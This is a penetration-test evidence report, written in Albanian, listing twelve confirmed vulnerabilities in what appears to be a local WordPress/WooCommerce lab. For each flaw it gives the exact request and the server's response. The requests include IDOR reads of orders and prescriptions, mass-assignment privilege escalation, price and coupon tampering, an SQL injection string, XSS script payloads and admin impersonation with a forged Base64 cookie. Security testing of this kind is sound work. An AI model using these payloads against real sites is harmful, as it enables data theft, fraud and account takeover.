# Evidenca e testimit — 12 dobësi (command-line, 18–19 Dhjetor 2026)
> Serveri: http://localhost:8080 (bind 127.0.0.1). Login: customerA (uid 2) / CustA!2026; customerB (uid 3). Admin = uid 1.
> Të gjitha u konfirmuan; #2 dhe #4 u kthyen në gjendjen fillestare pas testit.

| # | Dobësia | Kërkesa | Përgjigja (evidenca) |
|---|---------|---------|----------------------|
| 1 | IDOR porositë | `GET order/14` (si customerA) | `{"id":14,"customer":3,"total":"8.00","email":"cust3@wc-lab.test","name":"Test User3","address":"Rr. Test 3, Prishtine"}` |
| 2 | Broken access (status) | `POST order-status id=14&status=completed` | `{"ok":true,"id":14,"status":"completed"}` (klient → veprim admini) |
| 3 | IDOR recetat | `GET prescription/2` (si customerA) | `{"user_id":3,"text":"Rx #2 (customerB): Sertraline 50mg, 1x/day, 30 days."}` |
| 4 | Priv-esc (mass assignment) | `POST profile user_id=2&role=administrator` | `{"ok":true,"user_id":2,"role":"administrator"}` → wp-cli konfirmoi roli = **administrator** |
| 5 | Çmim nga klienti | `POST cart-add product_id=11&price=0.01&quantity=1` | `{"real_price":"8.00","charged_unit_price":0.01,"line_total":0.01}` |
| 6 | Sasi negative | `POST cart-add product_id=11&quantity=-5` | `{"charged_unit_price":8,"quantity":-5,"line_total":-40}` |
| 7 | Ripërdorim kuponi | `POST coupon code=SAVE99` (x2) | `discount_percent:99` të dyja herët; `times_used_total` 1 → 2, pa limit |
| 8 | SQL Injection | `GET product-lookup?sku=' OR '1'='1` | `query: ...WHERE sku = '' OR '1'='1'`; ktheu **të 3 rreshtat** |
| 9 | Stored XSS | `POST note text=<script>alert('xss9')</script>` → `GET notes` | `<div class="note"><script>alert('xss9')</script></div>` (i paenkoduar) |
| 10 | Reflected XSS | `GET search?q=<script>alert('xss10')</script>` | `<h3>Results for: <script>alert('xss10')</script></h3>` (i reflektuar i papërpunuar) |
| 11 | Info disclosure | `GET debug` | `{"php_version":"8.2.12","wp_version":"7.2","db_host":"127.0.0.1:3306","db_name":"wc_lab","abspath":"C:\\xampp\\htdocs\\wc-lab/","admin_email":"admin@wc-lab.test"}` |
| 12 | Cookie i falsifikueshëm | `GET me` me `Cookie: lab_uid=MQ==` (Base64 i "1") | `{"uid":1,"role":"admin","login":"admin","email":"admin@wc-lab.test"}` — imitim i adminit |

## Kontrolle mbështetëse
- Pa cookie: `order/14` dhe `prescription/2` → **401** (kërkohet login, por JO pronësi → vetëm autorizimi mungon).
- Control #12: `lab_uid=Mg==` ("2") → kthehet customerA; `lab_uid=MQ==` ("1") → kthehet admin. Identiteti = Base64 i thjeshtë, i panënshkruar.
